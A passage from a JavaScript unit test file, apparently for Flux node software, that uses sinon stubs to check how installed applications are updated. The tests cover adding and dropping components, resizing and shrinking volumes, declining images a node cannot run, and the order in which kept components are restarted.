        expect(unrunnableSpecifications.reasonFor('myapp', 'newhash')).to.equal('Architecture amd64 not supported by nginx:2.0');
      });

      it('declines an update the node cannot take, touching nothing', async () => {
        dbHelper.findOneInDatabase.resolves({ ...v3, hash: 'newhash', repotag: 'nginx:2.0' });
        appInstallerModule.checkAppRequirements.rejects(new Error('Insufficient space on Flux Node to spawn an application'));

        await updateInstalledApps();

        sinon.assert.notCalled(appInstallerModule.verifyAndPullImage);
        sinon.assert.notCalled(softUninstall);
        sinon.assert.notCalled(dbHelper.updateOneInDatabase);
      });

      it('keeps its volume for a resize, resized between taking it down and installing it from the pulled image', async () => {
        dbHelper.findOneInDatabase.resolves({ ...v3, hash: 'newhash', hdd: 10 });

        await updateInstalledApps();

        sinon.assert.calledOnceWithExactly(volumeService.checkResize, 'fluxmyapp', 10);
        sinon.assert.calledOnceWithExactly(volumeService.resizeVolume, 'fluxmyapp', 10, sinon.match.instanceOf(AbortSignal));
        sinon.assert.callOrder(softUninstall, volumeService.resizeVolume, softInstall);
        sinon.assert.calledWithMatch(softInstall, sinon.match.any, 'myapp', false, null, sinon.match.any, { imagePulled: true });
        sinon.assert.notCalled(hardUninstall);
        sinon.assert.notCalled(hardInstall);
        sinon.assert.notCalled(appsRuntimeState.setVolumeOwed);
      });

      it('waits for the file operation running on a volume it shrinks, touching nothing', async () => {
        volumeService.wouldShrink.withArgs('fluxmyapp', 3).resolves(true);
        dbHelper.findOneInDatabase.resolves({ ...v3, hash: 'newhash', hdd: 3 });
        // eslint-disable-next-line global-require
        const reserve = sinon.stub(require('../../ZelBack/src/services/appSystem/volumeExecutor'), 'reserveVolume').returns(null);

        expect(await advancedWorkflows.applyAppUpdate('myapp')).to.deep.equal({ kind: 'busy' });

        sinon.assert.calledOnceWithExactly(reserve, 'fluxmyapp');
        sinon.assert.notCalled(softUninstall);
        sinon.assert.notCalled(volumeService.resizeVolume);
        sinon.assert.notCalled(dbHelper.updateOneInDatabase);
      });

      it('declines a resize its volume cannot take, touching nothing', async () => {
        volumeService.checkResize.resolves({ fits: false, refusal: 'the volume of fluxmyapp holds 4.6 GB, more than fits in 3 GB' });
        dbHelper.findOneInDatabase.resolves({ ...v3, hash: 'newhash', hdd: 3 });

        await updateInstalledApps();

        sinon.assert.notCalled(softUninstall);
        sinon.assert.notCalled(hardUninstall);
        sinon.assert.notCalled(volumeService.resizeVolume);
        sinon.assert.notCalled(dbHelper.updateOneInDatabase);
      });

    });

    // The canary for it: an application this pass redeploys is judged by the installer
    // that rebuilds it, so asking for it again buys a walk of the whole app table.
    it('does not ask the sweep about an application it redeployed', async () => {
      const requestComplianceSweep = sinon.stub(imageManager, 'requestComplianceSweep').resolves();
      const softUninstallComponent = sinon.stub(appUninstaller, 'softUninstallComponent').resolves();

      await updateInstalledApps();

      expect(
        softUninstallComponent.called,
        'the fixture is wrong: this pass never reached the redeployment it is about',
      ).to.be.true;
      expect(
        requestComplianceSweep.called,
        'a redeployed application was swept for as though nothing had judged it',
      ).to.be.false;
    });

    // An update that adds or drops components is applied component by component:
    // the ones it keeps are left alone or replaced as any other update replaces
    // them, an added one is installed with a volume of its own, a dropped one is
    // removed with its data. The app is never removed and installed again for it.
    describe('an update that adds or drops components', () => {
      const web = installedApp.compose[0];
      const db = { ...web, name: 'db', ports: ['31001'] };
      const v8 = (compose, hash) => ({
        ...installedApp, version: 8, enterprise: '', hash, compose,
      });
      let removeAppLocally;
      let announceRemoval;
      let registerAppLocally;
      let forgetComponent;
      let softUninstallComponent;
      let hardUninstallComponent;
      let installApplicationSoft;
      let replaceRow;
      let reconcileSwapPool;
      let enqueue;
      let publish;

      // installed is what the node runs, listed what the registry now lists
      function update(installed, listed) {
        dbHelper.findInDatabase.resolves([installed]);
        dbHelper.findOneInDatabase.resolves(listed);
        registryManager.getApplicationSpecifications.resolves(listed);
      }
      const updated = () => publish.getCalls().filter((call) => call.args[0] === 'app:updated').map((call) => call.args[1]);

      beforeEach(() => {
        removeAppLocally = sinon.stub(appUninstaller, 'removeAppLocally').resolves(RemovalOutcome.REMOVED);
        announceRemoval = sinon.stub(appUninstaller, 'announceRemoval').resolves();
        forgetComponent = sinon.stub(appUninstaller, 'forgetComponent').resolves();
        softUninstallComponent = sinon.stub(appUninstaller, 'softUninstallComponent').resolves();
        hardUninstallComponent = sinon.stub(appUninstaller, 'hardUninstallComponent').resolves();
        registerAppLocally = sinon.stub(appInstaller, 'registerAppLocally').resolves(InstallOutcome.INSTALLED);
        installApplicationSoft = sinon.stub(appInstaller, 'installApplicationSoft').resolves(true);
        replaceRow = sinon.stub(dbHelper, 'replaceOneInDatabase').resolves({ acknowledged: true });
        reconcileSwapPool = sinon.stub(appSwapPoolService, 'reconcile').resolves();
        sinon.stub(appNetworkLinker, 'checkAppNetworkRequirements').resolves();
        sinon.stub(registryManager, 'getApplicationSpecifications');
        sinon.stub(volumeService, 'ensureMountPathsExist').resolves();
        sinon.stub(appInspector, 'startAppMonitoring');
        sinon.stub(appsRuntimeState, 'requestRestart').resolves();
        sinon.stub(appReconciler, 'applyIntent').callsFake(async (identifier, mutate) => {
          await mutate();
          return true;
        });
        sinon.stub(appReconciler, 'componentIdsOf').resolves(['web_myapp', 'db_myapp']);
        // every kept component runs, unless a test says otherwise
        sinon.stub(appReconciler, 'restartRunning').callsFake(async (identifiers) => identifiers);
        enqueue = sinon.stub(appReconciler, 'enqueue');
        publish = sinon.spy(fluxEventBus, 'publish');
      });

      it('installs a component the update adds with a volume of its own, and leaves the one it keeps running', async () => {
        update(v8([web], 'oldhash'), v8([web, db], 'newhash'));

        await updateInstalledApps();

        sinon.assert.calledOnceWithMatch(registerAppLocally, sinon.match({ name: 'myapp', hash: 'newhash' }), sinon.match({ name: 'db' }), undefined, false, { parent: sinon.match.object, imagePulled: true });
        sinon.assert.callOrder(appInstaller.verifyAndPullImage, replaceRow, registerAppLocally);
        sinon.assert.notCalled(softUninstallComponent);
        sinon.assert.notCalled(hardUninstallComponent);
        sinon.assert.notCalled(hardUninstallComponent);
        sinon.assert.notCalled(removeAppLocally);
        sinon.assert.notCalled(announceRemoval);
        expect(updated()).to.deep.equal([{
          name: 'myapp', hash: 'newhash', added: ['db'], dropped: [], replaced: [],
        }]);
      });

      // A component an update leaves running holds what it looked up at its start: the
      // address of a sibling the update has replaced.
      describe('the restart of what it keeps', () => {
        const cache = { ...web, name: 'cache', ports: ['31002'], containerData: 'g:/data' };
        const restarted = () => appReconciler.restartRunning.args.flatMap(([identifiers]) => identifiers);

        beforeEach(() => {
          sinon.stub(dockerServiceModule, 'appDockerRestart').resolves();
        });

        it('restarts each component it keeps once the replaced one is back, and not the replaced one', async () => {
          update(v8([web, db, cache], 'oldhash'), v8([web, { ...db, description: 'again' }, cache], 'newhash'));

          await updateInstalledApps();

          sinon.assert.calledOnce(installApplicationSoft);
          expect(restarted()).to.deep.equal(['web_myapp', 'cache_myapp']);
          expect(appReconciler.restartRunning.firstCall.calledAfter(installApplicationSoft.firstCall), 'restarted before its sibling was back').to.equal(true);
        });

        it('restarts what it keeps when it adds a component, and not the one it adds', async () => {
          update(v8([web], 'oldhash'), v8([web, db], 'newhash'));

          await updateInstalledApps();

          sinon.assert.calledOnce(registerAppLocally);
          expect(restarted()).to.deep.equal(['web_myapp']);
        });

        it('restarts nothing when it replaced every component', async () => {
          update(v8([web], 'oldhash'), v8([{ ...web, description: 'again' }], 'newhash'));

          await updateInstalledApps();

          sinon.assert.calledOnce(installApplicationSoft);
          expect(restarted()).to.deep.equal([]);
        });

        it('restarts nothing when it made no container', async () => {
          update(v8([web, db], 'oldhash'), v8([db, web], 'newhash'));

          await updateInstalledApps();

          expect(updated(), 'canary: the update was applied').to.have.lengthOf(1);
          sinon.assert.notCalled(installApplicationSoft);
          sinon.assert.notCalled(registerAppLocally);
          expect(restarted()).to.deep.equal([]);
        });

        it('restarts nothing when a component did not come back', async () => {
          installApplicationSoft.rejects(new Error('image pull failed'));
          update(v8([web, db], 'oldhash'), v8([web, { ...db, description: 'again' }], 'newhash'));

          await updateInstalledApps();

          sinon.assert.calledOnce(installApplicationSoft);
          expect(restarted()).to.deep.equal([]);
        });

        // The reconciler decides what runs on this node, and which of the kept components
        // owe a restart.
        it('asks the reconciler, and never docker', async () => {
          update(v8([cache, db], 'oldhash'), v8([cache, { ...db, description: 'again' }], 'newhash'));

          await updateInstalledApps();

          sinon.assert.calledOnceWithExactly(appReconciler.restartRunning, ['cache_myapp']);
          sinon.assert.notCalled(appsRuntimeState.requestRestart);
          sinon.assert.notCalled(dockerServiceModule.appDockerRestart);
        });

        // The reconciler puts off a pass on an app an operation holds, so the restart is
        // asked for while the update holds the app and waited for once it does not.
        it('is over only once every one asked for has been passed, all at once, with the app let go', async () => {
          update(v8([web, db, cache], 'oldhash'), v8([web, { ...db, description: 'again' }, cache], 'newhash'));
          const asked = [];
          const passes = [];
          appReconciler.restartRunning.callsFake(async (identifiers) => {
            asked.push([identifiers, operationRegistry.isHeld('myapp')]);
            return identifiers;
          });
          appReconciler.applyIntent.callsFake(async (identifier) => new Promise((resolve) => {
            passes.push({ identifier, held: operationRegistry.isHeld('myapp'), end: () => resolve(true) });
          }));

          let over = false;
          const updating = advancedWorkflows.applyAppUpdate('myapp').then((outcome) => { over = true; return outcome; });
          while (passes.length < 2) {
            // eslint-disable-next-line no-await-in-loop
            await new Promise((resolve) => { setImmediate(resolve); });
          }

          expect(asked, 'asked for while the update holds the app').to.deep.equal([[['web_myapp', 'cache_myapp'], true]]);
          expect(passes.map(({ identifier, held }) => [identifier, held])).to.deep.equal([['web_myapp', false], ['cache_myapp', false]]);
          sinon.assert.alwaysCalledWithMatch(appReconciler.applyIntent, sinon.match.string, sinon.match.func, { awaitPass: true });
          passes[0].end();
          await new Promise((resolve) => { setImmediate(resolve); });
          expect(over, 'over with a component still to be restarted').to.equal(false);
          passes[1].end();
          expect(await updating).to.deep.equal({ kind: 'switched' });
        });

        it('waits for no pass of a kept component the reconciler did not ask', async () => {
          update(v8([web, db, cache], 'oldhash'), v8([web, { ...db, description: 'again' }, cache], 'newhash'));
          appReconciler.restartRunning.resolves(['web_myapp']);
          appReconciler.applyIntent.resolves(true);

          expect(await advancedWorkflows.applyAppUpdate('myapp')).to.deep.equal({ kind: 'switched' });

          sinon.assert.calledOnceWithMatch(appReconciler.applyIntent, 'web_myapp', sinon.match.func, { awaitPass: true });
        });

        it('is over when the reconciler cannot be asked', async () => {
          update(v8([web, db], 'oldhash'), v8([web, { ...db, description: 'again' }], 'newhash'));
          appReconciler.restartRunning.rejects(new Error('docker is down'));

          expect(await advancedWorkflows.applyAppUpdate('myapp')).to.deep.equal({ kind: 'switched' });

          sinon.assert.neverCalledWithMatch(appReconciler.applyIntent, sinon.match.string, sinon.match.func, { awaitPass: true });
        });
      });

      // The pass reads the apps only to pick which to ask about; the app's manager
      // reads the app again once it holds it, and decides there.
      it('leaves an app its manager finds already at the listed specification', async () => {
        update(v8([web], 'oldhash'), v8([web, db], 'newhash'));
        dbHelper.findInDatabase.onCall(1).resolves([v8([web, db], 'newhash')]);

        await updateInstalledApps();

        expect(dbHelper.findInDatabase.callCount, 'canary: the manager read the app').to.equal(2);
        sinon.assert.notCalled(appInstaller.verifyAndPullImage);
        sinon.assert.notCalled(dbHelper.updateOneInDatabase);
        sinon.assert.notCalled(replaceRow);
        sinon.assert.notCalled(registerAppLocally);
        expect(updated()).to.deep.equal([]);
      });

      it('brings the row to the listed specification from the app as its manager reads it', async () => {
        update(v8([web, db], 'oldhash'), v8([web, { ...db, hdd: db.hdd + 5 }], 'newhash'));
        // already at the listed disk once the manager holds it, under an older hash
        dbHelper.findInDatabase.onCall(1).resolves([v8([web, { ...db, hdd: db.hdd + 5 }], 'midhash')]);

        await updateInstalledApps();

        sinon.assert.notCalled(hardUninstallComponent);
        sinon.assert.notCalled(replaceRow);
        sinon.assert.calledWithMatch(dbHelper.updateOneInDatabase, sinon.match.any, sinon.match.any, { name: 'myapp' }, { $set: sinon.match({ hash: 'newhash' }) });
      });

      it('leaves an app no longer installed once its manager holds it', async () => {
        update(v8([web], 'oldhash'), v8([web, db], 'newhash'));
        dbHelper.findInDatabase.onCall(1).resolves([]);

        await updateInstalledApps();

        expect(dbHelper.findInDatabase.callCount, 'canary: the manager read the app').to.equal(2);
        expect(dbHelper.findOneInDatabase.callCount, 'the manager read the registry for an app it no longer has').to.equal(0);

        sinon.assert.notCalled(replaceRow);
        sinon.assert.notCalled(registerAppLocally);
        expect(updated()).to.deep.equal([]);
      });

      it('pulls the image of every component it installs while the app runs, and installs from it', async () => {
        update(v8([web, db], 'oldhash'), v8([{ ...web, repotag: 'nginx:2.0' }, db], 'newhash'));

        await updateInstalledApps();

        sinon.assert.calledOnceWithMatch(appInstaller.verifyAndPullImage, sinon.match({ name: 'web', repotag: 'nginx:2.0' }), 'myapp', true, null, sinon.match({ hash: 'newhash' }));
        sinon.assert.callOrder(appInstaller.verifyAndPullImage, softUninstallComponent);
        sinon.assert.calledOnceWithMatch(installApplicationSoft, sinon.match({ name: 'web' }), 'myapp', true, undefined, sinon.match.object, sinon.match({ imagePulled: true }));
      });

      it('leaves the app as it is when an image cannot be pulled', async () => {
        update(v8([web], 'oldhash'), v8([web, db], 'newhash'));
        appInstaller.verifyAndPullImage.rejects(new Error('toomanyrequests: rate limit exceeded'));

        await updateInstalledApps();

        sinon.assert.notCalled(appsRuntimeState.setVolumeOwed);
        sinon.assert.notCalled(replaceRow);
        sinon.assert.notCalled(registerAppLocally);
        sinon.assert.calledWithMatch(publish, 'app:updateDeclined', { name: 'myapp', hash: 'newhash', unrunnable: false });
      });

      it('announces the version it held until its containers have started: marked before anything comes down', async () => {
        update(v8([web, db], 'oldhash'), v8([{ ...web, repotag: 'nginx:2.0' }], 'newhash'));
        const marked = sinon.stub(appsRuntimeState, 'setSwitchingFrom').resolves();

        await updateInstalledApps();

        sinon.assert.calledOnceWithExactly(marked, 'myapp', 'oldhash');
        sinon.assert.callOrder(marked, hardUninstallComponent, replaceRow);
        sinon.assert.callOrder(marked, softUninstallComponent);
      });

      it('takes nothing down when the version it held cannot be marked', async () => {
        update(v8([web, db], 'oldhash'), v8([{ ...web, repotag: 'nginx:2.0' }], 'newhash'));
        sinon.stub(appsRuntimeState, 'setSwitchingFrom').rejects(new Error('connection reset'));

        await updateInstalledApps();

        sinon.assert.notCalled(hardUninstallComponent);
        sinon.assert.notCalled(softUninstallComponent);
        sinon.assert.notCalled(replaceRow);
      });

      it('owes a new volume to a component it adds, before the row names it', async () => {
        update(v8([web], 'oldhash'), v8([web, db], 'newhash'));

        await updateInstalledApps();

        sinon.assert.calledOnceWithExactly(appsRuntimeState.setVolumeOwed, 'db_myapp');
        sinon.assert.callOrder(appsRuntimeState.setVolumeOwed, replaceRow, registerAppLocally);
      });

      it('resizes a component whose disk changes on its own volume, owing none, and removes one it drops', async () => {
        update(v8([web, db], 'oldhash'), v8([{ ...web, hdd: web.hdd + 5 }], 'newhash'));

        await updateInstalledApps();

        sinon.assert.calledOnceWithMatch(hardUninstallComponent, 'myapp', 'fluxdb_myapp');
        expect(hardUninstallComponent.firstCall.args[6], 'db, which the update drops, came down owed a volume').to.equal(undefined);
        sinon.assert.calledOnceWithMatch(softUninstallComponent, 'myapp', 'fluxweb_myapp');
        sinon.assert.calledOnceWithExactly(volumeService.resizeVolume, 'fluxweb_myapp', web.hdd + 5, sinon.match.instanceOf(AbortSignal));
        sinon.assert.callOrder(softUninstallComponent, replaceRow, volumeService.resizeVolume);
        sinon.assert.notCalled(appsRuntimeState.setVolumeOwed);
        expect(updated()[0]).to.deep.include({ dropped: ['db'], replaced: ['web'] });
      });

      describe('a volume it shrinks', () => {
        const DB = 'fluxdb_myapp';
        // web mounts db's volume.
        const reader = { ...web, containerData: '/data|0:/db' };
        const shrunk = { ...db, hdd: db.hdd - 1 };
        const identifiers = (stub) => stub.getCalls().map((call) => call.args[1]);
        let reserve;
        let release;
        let copies;

        beforeEach(() => {
          release = sinon.stub();
          // eslint-disable-next-line global-require
          reserve = sinon.stub(require('../../ZelBack/src/services/appSystem/volumeExecutor'), 'reserveVolume').returns(release);
          // eslint-disable-next-line global-require
          copies = require('../../ZelBack/src/services/appLifecycle/shrinkCopies');
          sinon.stub(copies, 'prepare').resolves('ready');
          sinon.stub(copies, 'methodFor').returns('inPlace');
          sinon.stub(copies, 'swap').resolves(true);
          // eslint-disable-next-line global-require
          sinon.stub(require('../../ZelBack/src/services/syncthingService'), 'getConfigFolders').resolves([]);
          volumeService.wouldShrink.withArgs(DB, shrunk.hdd).resolves(true);
          update(v8([db, reader], 'oldhash'), v8([shrunk, reader], 'newhash'));
        });

        it('is copied while the app runs: preparing asks for its copy and waits while it is made', async () => {
          copies.prepare.resolves('copying');

          expect(await advancedWorkflows.applyAppUpdate('myapp', { prepareOnly: true })).to.deep.equal({ kind: 'copying' });
          sinon.assert.calledOnceWithExactly(copies.prepare, 'myapp', 'newhash', [{ appId: DB, hdd: shrunk.hdd }]);
          sinon.assert.notCalled(softUninstallComponent);
        });

        it('is ready to switch once its copy is, or once it has to be shrunk in place', async () => {
          expect(await advancedWorkflows.applyAppUpdate('myapp', { prepareOnly: true })).to.include({ kind: 'ready', inPlace: false });

          copies.prepare.resolves('inPlace');
          expect(await advancedWorkflows.applyAppUpdate('myapp', { prepareOnly: true })).to.include({ kind: 'ready', inPlace: true });
        });

        it('takes up a shrink an earlier switch could not make, owed the size this update gives it', async () => {
          update(v8([shrunk, reader], 'oldhash'), v8([shrunk, { ...reader, repotag: 'nginx:2.0' }], 'newhash'));
          appsRuntimeState.getResizeOwed.withArgs(DB).resolves(shrunk.hdd);
          copies.methodFor.returns('copy');

          expect(await advancedWorkflows.applyAppUpdate('myapp', { prepareOnly: true })).to.include({ kind: 'ready' });
          sinon.assert.calledOnceWithExactly(copies.prepare, 'myapp', 'newhash', [{ appId: DB, hdd: shrunk.hdd }]);

          await updateInstalledApps();
          expect(identifiers(softUninstallComponent)).to.include.members(['fluxweb_myapp', DB]);
          sinon.assert.calledWithExactly(copies.swap, DB);
          expect(copies.swap.firstCall.calledBefore(installApplicationSoft.firstCall)).to.equal(true);
        });

        it('resizes nothing for a volume owed another size than this update gives it', async () => {
          update(v8([shrunk, reader], 'oldhash'), v8([shrunk, { ...reader, repotag: 'nginx:2.0' }], 'newhash'));
          appsRuntimeState.getResizeOwed.withArgs(DB).resolves(shrunk.hdd + 3);

          expect(await advancedWorkflows.applyAppUpdate('myapp', { prepareOnly: true })).to.include({ kind: 'ready' });
          sinon.assert.notCalled(copies.prepare);
        });

        it('asks for no copy for a volume that only grows', async () => {
          update(v8([db, reader], 'oldhash'), v8([{ ...db, hdd: db.hdd + 1 }, reader], 'newhash'));

          expect(await advancedWorkflows.applyAppUpdate('myapp', { prepareOnly: true })).to.include({ kind: 'ready', inPlace: false });
          sinon.assert.notCalled(copies.prepare);
        });

        it('has its copy put in place with every component that mounts it down, held against file operations, before any is installed', async () => {
          copies.methodFor.returns('copy');

          await updateInstalledApps();

          expect(identifiers(softUninstallComponent)).to.deep.equal(['fluxweb_myapp', DB]);
          sinon.assert.calledOnceWithExactly(copies.swap, DB);
          sinon.assert.notCalled(volumeService.resizeVolume);
          sinon.assert.callOrder(reserve, softUninstallComponent, replaceRow, copies.swap, release, installApplicationSoft);
        });

        it('keeps its size, owed, and the update still goes live, when it can be neither copied nor shrunk in place', async () => {
          copies.methodFor.returns('keep');

          await updateInstalledApps();

          sinon.assert.notCalled(copies.swap);
          sinon.assert.notCalled(volumeService.resizeVolume);
          sinon.assert.calledWithExactly(appsRuntimeState.setResizeOwed, DB, shrunk.hdd);
          sinon.assert.called(installApplicationSoft);
          expect(updated()[0].replaced).to.deep.equal(['db', 'web']);
        });

        it('is in use by no component while it shrinks in place: each that mounts it comes down first and is installed after', async () => {
          await updateInstalledApps();

          expect(identifiers(softUninstallComponent)).to.deep.equal(['fluxweb_myapp', DB]);
          sinon.assert.calledOnceWithExactly(volumeService.resizeVolume, DB, shrunk.hdd, sinon.match.instanceOf(AbortSignal));
          expect(softUninstallComponent.lastCall.calledBefore(volumeService.resizeVolume.firstCall)).to.equal(true);
          expect(volumeService.resizeVolume.firstCall.calledBefore(installApplicationSoft.firstCall)).to.equal(true);
          expect(updated()[0].replaced).to.deep.equal(['db', 'web']);
        });

        it('counts the components that mount it among those the switch takes down', async () => {
          expect(await advancedWorkflows.applyAppUpdate('myapp', { prepareOnly: true })).to.include({ kind: 'ready', changed: 2 });
        });

        it('leaves a component that mounts it running when it grows', async () => {
          update(v8([db, reader], 'oldhash'), v8([{ ...db, hdd: db.hdd + 1 }, reader], 'newhash'));

          await updateInstalledApps();

          expect(identifiers(softUninstallComponent)).to.deep.equal([DB]);
          expect(updated()[0].replaced).to.deep.equal(['db']);
        });

        it('is held against file operations from before anything is taken down until it has its new size', async () => {
          await updateInstalledApps();

          sinon.assert.calledOnceWithExactly(reserve, DB);
          sinon.assert.callOrder(reserve, softUninstallComponent, volumeService.resizeVolume, release, installApplicationSoft);
        });

        it('is not held for a volume that grows', async () => {
          update(v8([db, reader], 'oldhash'), v8([{ ...db, hdd: db.hdd + 1 }, reader], 'newhash'));

          await updateInstalledApps();

          sinon.assert.notCalled(reserve);
        });

        it('is let go when the update fails', async () => {
          softUninstallComponent.rejects(new Error('docker does not answer'));

          await updateInstalledApps();

          sinon.assert.called(release);
          sinon.assert.notCalled(volumeService.resizeVolume);
        });

        it('waits for the file operation running on it, touching nothing', async () => {
          reserve.returns(null);

          expect(await advancedWorkflows.applyAppUpdate('myapp')).to.deep.equal({ kind: 'busy' });

          sinon.assert.notCalled(softUninstallComponent);
          sinon.assert.notCalled(replaceRow);
          sinon.assert.notCalled(volumeService.resizeVolume);
        });

        it('lets go of the volumes it holds when a file operation runs on another', async () => {
          volumeService.wouldShrink.resolves(true);
          update(v8([db, web], 'oldhash'), v8([shrunk, { ...web, hdd: web.hdd - 1 }], 'newhash'));
          reserve.withArgs('fluxweb_myapp').returns(null);

          expect(await advancedWorkflows.applyAppUpdate('myapp')).to.deep.equal({ kind: 'busy' });

          sinon.assert.calledOnce(release);
          sinon.assert.notCalled(softUninstallComponent);
        });
      });

      it('installs a component whose volume could not be resized on the volume it has, with what it holds', async () => {
        update(v8([web], 'oldhash'), v8([{ ...web, hdd: web.hdd + 5 }], 'newhash'));
        volumeService.resizeVolume.rejects(new Error('the filesystem of fluxweb_myapp could not be grown'));

        await updateInstalledApps();

        sinon.assert.calledOnce(volumeService.resizeVolume);
        sinon.assert.notCalled(hardUninstallComponent);
        sinon.assert.notCalled(registerAppLocally);
        expect(updated()[0]).to.deep.include({ replaced: ['web'] });
        sinon.assert.calledOnceWithExactly(appsRuntimeState.setResizeOwed, 'fluxweb_myapp', web.hdd + 5);
        sinon.assert.callOrder(appsRuntimeState.setResizeOwed, replaceRow);
      });

      it('owes a resize from before the row names it until it is made', async () => {
        update(v8([web], 'oldhash'), v8([{ ...web, hdd: web.hdd + 5 }], 'newhash'));

        await updateInstalledApps();

        expect(appsRuntimeState.setResizeOwed.args).to.deep.equal([['fluxweb_myapp', web.hdd + 5], ['web_myapp', null]]);
        expect(appsRuntimeState.setResizeOwed.firstCall.calledBefore(replaceRow.firstCall)).to.equal(true);
        expect(appsRuntimeState.setResizeOwed.secondCall.calledAfter(volumeService.resizeVolume.firstCall)).to.equal(true);
      });

      it('checks the image of every component the update installs before it touches the app, and declines one this node cannot run', async () => {
        update(v8([web], 'oldhash'), v8([web, db], 'newhash'));
        appInstaller.verifyAndPullImage.withArgs(sinon.match({ name: 'db' })).rejects(new appInstaller.ImageUnsupportedError(
          'Architecture amd64 not supported by nginx:1.0',
          { repotag: 'nginx:1.0', digest: 'sha256:found' },
        ));

        await updateInstalledApps();

        expect(unrunnableSpecifications.imageFor('myapp', 'newhash')).to.deep.equal({ component: 'db', repotag: 'nginx:1.0', digest: 'sha256:found' });
        sinon.assert.calledOnceWithMatch(appInstaller.verifyAndPullImage, sinon.match({ name: 'db' }), 'myapp', true, null, sinon.match({ hash: 'newhash' }));
        sinon.assert.notCalled(replaceRow);
        sinon.assert.notCalled(registerAppLocally);
        sinon.assert.notCalled(softUninstallComponent);
        sinon.assert.notCalled(hardUninstallComponent);
        sinon.assert.notCalled(hardUninstallComponent);
        sinon.assert.notCalled(removeAppLocally);
        sinon.assert.calledWithMatch(publish, 'app:updateDeclined', { name: 'myapp', hash: 'newhash', unrunnable: true });
        expect(unrunnableSpecifications.reasonFor('myapp', 'newhash')).to.equal('Architecture amd64 not supported by nginx:1.0');
      });

      it('leaves an app whose installed row could not be decrypted as it is, and says so', async () => {
        const installed = v8([web], 'oldhash');
        update(installed, v8([web, db], 'newhash'));
        sinon.stub(appQueryService, 'decryptEnterpriseApps').resolves({ readable: [], unreadable: [installed], inPlace: [installed] });

        await updateInstalledApps();

        sinon.assert.notCalled(appInstaller.verifyAndPullImage);
        sinon.assert.notCalled(replaceRow);
        sinon.assert.notCalled(registerAppLocally);
        sinon.assert.notCalled(softUninstallComponent);
        sinon.assert.notCalled(hardUninstallComponent);
        sinon.assert.notCalled(removeAppLocally);
        sinon.assert.calledWithMatch(publish, 'app:updateDeclined', { name: 'myapp', hash: 'newhash', reason: 'its installed specification could not be decrypted' });
      });

      it('leaves the app as it is for a later pass when the registry does not answer for an image, and records nothing', async () => {
        update(v8([web], 'oldhash'), v8([web, db], 'newhash'));
        appInstaller.verifyAndPullImage.rejects(new Error('Too many requests'));

        await updateInstalledApps();

        sinon.assert.notCalled(replaceRow);
        sinon.assert.notCalled(registerAppLocally);
        sinon.assert.calledWithMatch(publish, 'app:updateDeclined', { name: 'myapp', hash: 'newhash', unrunnable: false });
        expect(unrunnableSpecifications.reasonFor('myapp', 'newhash')).to.equal(null);
      });

      it('forgets it cannot run a specification once every image it installs is runnable here, before touching the app', async () => {
        unrunnableSpecifications.record('myapp', 'newhash', 'Architecture amd64 not supported by nginx:1.0');
        update(v8([web], 'oldhash'), v8([web, db], 'newhash'));
        let markWhenTouched;
        registerAppLocally.callsFake(async () => {
          markWhenTouched = unrunnableSpecifications.reasonFor('myapp', 'newhash');
          return InstallOutcome.INSTALLED;
        });

        await updateInstalledApps();

        expect(markWhenTouched, 'fixture: the update did not install db').to.not.equal(undefined);
        expect(markWhenTouched, 'the mark outlived the check that found every image runnable').to.equal(null);
      });

      it('keeps that it cannot run a specification while the registry does not answer for an image', async () => {
        unrunnableSpecifications.record('myapp', 'newhash', 'Architecture amd64 not supported by nginx:1.0');
        update(v8([web], 'oldhash'), v8([web, db], 'newhash'));
        appInstaller.verifyAndPullImage.rejects(new Error('Too many requests'));

        await updateInstalledApps();

        expect(unrunnableSpecifications.reasonFor('myapp', 'newhash')).to.equal('Architecture amd64 not supported by nginx:1.0');
      });

      it('keeps what it found of another specification when this one is runnable', async () => {
        unrunnableSpecifications.record('myapp', 'olderhash', 'Architecture amd64 not supported by nginx:1.0');
        update(v8([web], 'oldhash'), v8([web, db], 'newhash'));

        await updateInstalledApps();

        expect(unrunnableSpecifications.reasonFor('myapp', 'olderhash')).to.equal('Architecture amd64 not supported by nginx:1.0');
      });

      it('covers the swap of the components the new row names before any of them is installed', async () => {
        update(v8([web], 'oldhash'), v8([web, db], 'newhash'));

        await updateInstalledApps();

        sinon.assert.calledOnce(reconcileSwapPool);
        sinon.assert.calledOnce(registerAppLocally);
        sinon.assert.callOrder(replaceRow, reconcileSwapPool, registerAppLocally);
      });

      it('resizes the swap pool for an update that only drops a component', async () => {
        update(v8([web, db], 'oldhash'), v8([web], 'newhash'));

        await updateInstalledApps();

        sinon.assert.notCalled(registerAppLocally);
        sinon.assert.calledOnce(reconcileSwapPool);
        sinon.assert.callOrder(replaceRow, reconcileSwapPool);
      });

      it('removes a component the update drops with its data, and leaves the one it keeps running', async () => {
        update(v8([web, db], 'oldhash'), v8([web], 'newhash'));

        await updateInstalledApps();

        sinon.assert.calledOnceWithMatch(hardUninstallComponent, 'myapp', 'fluxdb_myapp', sinon.match({ name: 'db', ports: ['31001'] }), null, sinon.match.func);
        sinon.assert.calledOnceWithExactly(forgetComponent, 'myapp', 'db');
        sinon.assert.callOrder(hardUninstallComponent, replaceRow, forgetComponent);
        sinon.assert.notCalled(registerAppLocally);
        sinon.assert.notCalled(softUninstallComponent);
        sinon.assert.notCalled(removeAppLocally);
        sinon.assert.notCalled(announceRemoval);
        expect(updated()).to.deep.equal([{
          name: 'myapp', hash: 'newhash', added: [], dropped: ['db'], replaced: [],
        }]);
      });

      it('keeps what this node holds about a dropped component while the row still names it', async () => {
        update(v8([web, db], 'oldhash'), v8([web], 'newhash'));
        replaceRow.rejects(Object.assign(new Error('connection reset'), { name: 'MongoNetworkError' }));

        await updateInstalledApps();

        // the canary: the update reached the row
        sinon.assert.calledOnce(replaceRow);
        sinon.assert.calledOnceWithMatch(hardUninstallComponent, 'myapp', 'fluxdb_myapp');
        sinon.assert.notCalled(forgetComponent);
      });

      it('replaces a kept component that changed beside one the update adds', async () => {
        update(v8([web], 'oldhash'), v8([{ ...web, repotag: 'nginx:2.0' }, db], 'newhash'));

        await updateInstalledApps();

        sinon.assert.calledOnceWithMatch(softUninstallComponent, 'myapp', 'fluxweb_myapp', sinon.match({ repotag: 'nginx:1.0' }));
        sinon.assert.calledOnceWithMatch(installApplicationSoft, sinon.match({ name: 'web', repotag: 'nginx:2.0' }));
        sinon.assert.calledOnceWithMatch(registerAppLocally, sinon.match.any, sinon.match({ name: 'db' }));
        expect(updated()).to.deep.equal([{
          name: 'myapp', hash: 'newhash', added: ['db'], dropped: [], replaced: ['web'],
        }]);
      });

      // web mounts the data of the component at position 0
